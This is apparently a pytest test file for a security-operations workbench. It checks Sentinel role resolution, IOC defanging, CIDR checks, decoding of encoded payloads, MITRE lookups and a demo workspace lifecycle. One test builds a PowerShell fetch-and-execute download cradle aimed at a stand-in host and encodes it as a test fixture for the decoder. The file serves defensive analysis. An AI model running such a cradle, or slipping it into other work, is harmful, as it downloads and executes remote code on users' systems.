"""Focused tests for M0 Sentinel Agentic Workbench spine decoupling & SOC utilities."""
from __future__ import annotations

import asyncio
import base64
import json
from pathlib import Path


def test_sentinel_workspace_role_guids_recognized():
    from app.entra import workspace_rbac

    reader = workspace_rbac.resolve_sentinel_role(
        "/subscriptions/sub-1/providers/Microsoft.Authorization/roleDefinitions/8d289c81-5878-46d4-8554-54e1e3d8b5cb"
    )
    assert reader is not None
    assert reader["short_name"] == "Sentinel Reader"
    assert reader["privileged"] is False

    responder = workspace_rbac.resolve_sentinel_role("3e150937-b8fe-4cfb-8069-0eaf05ecd056")
    assert responder is not None
    assert responder["short_name"] == "Sentinel Responder"
    assert responder["privileged"] is True

    contributor = workspace_rbac.resolve_sentinel_role("ab8e14d6-4a74-4a29-9ba8-549422addade")
    assert contributor is not None
    assert contributor["short_name"] == "Sentinel Contributor"
    assert contributor["can_write"] is True

    la_reader = workspace_rbac.resolve_sentinel_role("73c42c96-874c-492b-b04d-ab87d138a893")
    assert la_reader is not None
    assert la_reader["short_name"] == "Log Analytics Reader"
    assert la_reader["can_write"] is False


def test_soc_builtin_tools_execute_cleanly():
    from app.agent.builtins import builtin_tools

    by_name = {t.name: t for t in builtin_tools()}
    assert {"soc_defang_ioc", "soc_cidr_check", "soc_decode_payload", "soc_mitre_lookup"} <= set(by_name)
    assert "azure_metrics" not in by_name

    # 1. Defang & refang roundtrip
    defanged = json.loads(
        asyncio.run(by_name["soc_defang_ioc"].handler({}, {"value": "https://c2.evil.example/a"}))["content"][0]
    )
    assert defanged["results"][0]["output"] == "hxxps[:]//c2[.]evil[.]example/a"
    refanged = json.loads(
        asyncio.run(
            by_name["soc_defang_ioc"].handler(
                {}, {"value": defanged["results"][0]["output"], "mode": "refang"}
            )
        )["content"][0]
    )
    assert refanged["results"][0]["output"] == "https://c2.evil.example/a"

    # 2. CIDR membership & cloud IMDS classification
    cidr_res = json.loads(
        asyncio.run(by_name["soc_cidr_check"].handler({}, {"ip": "10.24.5.9", "cidrs": ["10.24.0.0/16", "192.168.0.0/16"]}))["content"][0]
    )
    assert cidr_res["ip"]["classification"] == "private"
    assert cidr_res["is_match"] is True
    assert cidr_res["matched_cidrs"] == ["10.24.0.0/16"]

    imds_res = json.loads(
        asyncio.run(by_name["soc_cidr_check"].handler({}, {"ip": "169.254.169.254"}))["content"][0]
    )
    assert imds_res["ip"]["classification"] == "cloud_imds"

    # 3. PowerShell UTF-16LE -EncodedCommand decoding
    ps_cmd = "IEX (New-Object Net.WebClient).DownloadString('https://example.test/a.ps1')"
    b64 = base64.b64encode(ps_cmd.encode("utf-16le")).decode("ascii")
    dec_res = json.loads(
        asyncio.run(by_name["soc_decode_payload"].handler({}, {"payload": f"powershell.exe -NoP -enc {b64}"}))["content"][0]
    )
    assert any(ps_cmd in c["decoded"] for c in dec_res["candidates"])

    # 4. MITRE lookup
    mitre_res = json.loads(
        asyncio.run(by_name["soc_mitre_lookup"].handler({}, {"query": "T1059.001"}))["content"][0]
    )
    assert mitre_res["count"] >= 1
    assert mitre_res["techniques"][0]["id"] == "T1059.001"


def test_demo_catalog_lifecycle(tmp_path: Path, monkeypatch):
    import app.connectors.registry as conn_reg
    import app.demo_catalog as demo_cat
    import app.entra.cache as entra_cache
    import app.evidence.registry as ev_reg
    import app.insights.runs as ins_runs
    import app.insights.snapshots as ins_snaps
    import app.live_watch.service as lw_service

    monkeypatch.setattr(demo_cat, "_STATE_PATH", tmp_path / "demo_workspace.json")
    monkeypatch.setattr(ev_reg, "_INDEX", tmp_path / "evidence_locker.json")
    monkeypatch.setattr(ev_reg, "_BLOB_DIR", tmp_path / "evidence")
    monkeypatch.setattr(conn_reg, "_PATH", tmp_path / "connectors.json")
    monkeypatch.setattr(lw_service, "_PATH", tmp_path / "live_watch_campaigns.json")
    monkeypatch.setattr(ins_snaps, "_PATH", tmp_path / "insight_snapshots.json")
    monkeypatch.setattr(ins_runs, "_DIR", tmp_path / "insight_runs")
    entra_dir = tmp_path / "entra"
    monkeypatch.setattr(entra_cache, "_ROOT", entra_dir)
    monkeypatch.setattr(entra_cache, "_INDEX", entra_dir / "index.json")
    entra_cache.clear_memo()

    assert demo_cat.is_demo_loaded("t-demo")["loaded"] is False
    loaded = demo_cat.load_demo_workspace("t-demo")
    assert loaded["workspace_id"] == "contoso-global-sec-ws"
    assert not loaded["errors"]
    status_after_load = demo_cat.is_demo_loaded("t-demo")
    assert status_after_load["loaded"] is True
    assert status_after_load["present"] == {
        "workspace": True,
        "evidence_locker": True,
        "connectors": True,
        "live_watch": True,
        "entra": True,
    }

    unloaded = demo_cat.unload_demo_workspace("t-demo")
    assert not unloaded["errors"]
    status_after_unload = demo_cat.is_demo_loaded("t-demo")
    assert status_after_unload["loaded"] is False
    assert not any(status_after_unload["present"].values())


def test_app_boots_cleanly():
    from app.insights.sources import SOURCE_CATALOG
    from app.main import app

    assert app.title == "Sentinel Agentic Workbench"
    assert [s["id"] for s in SOURCE_CATALOG] == [
        "active_incidents",
        "ConnectorHealth",
        "FinOpsSpikes",
        "EntraPosture",
    ]
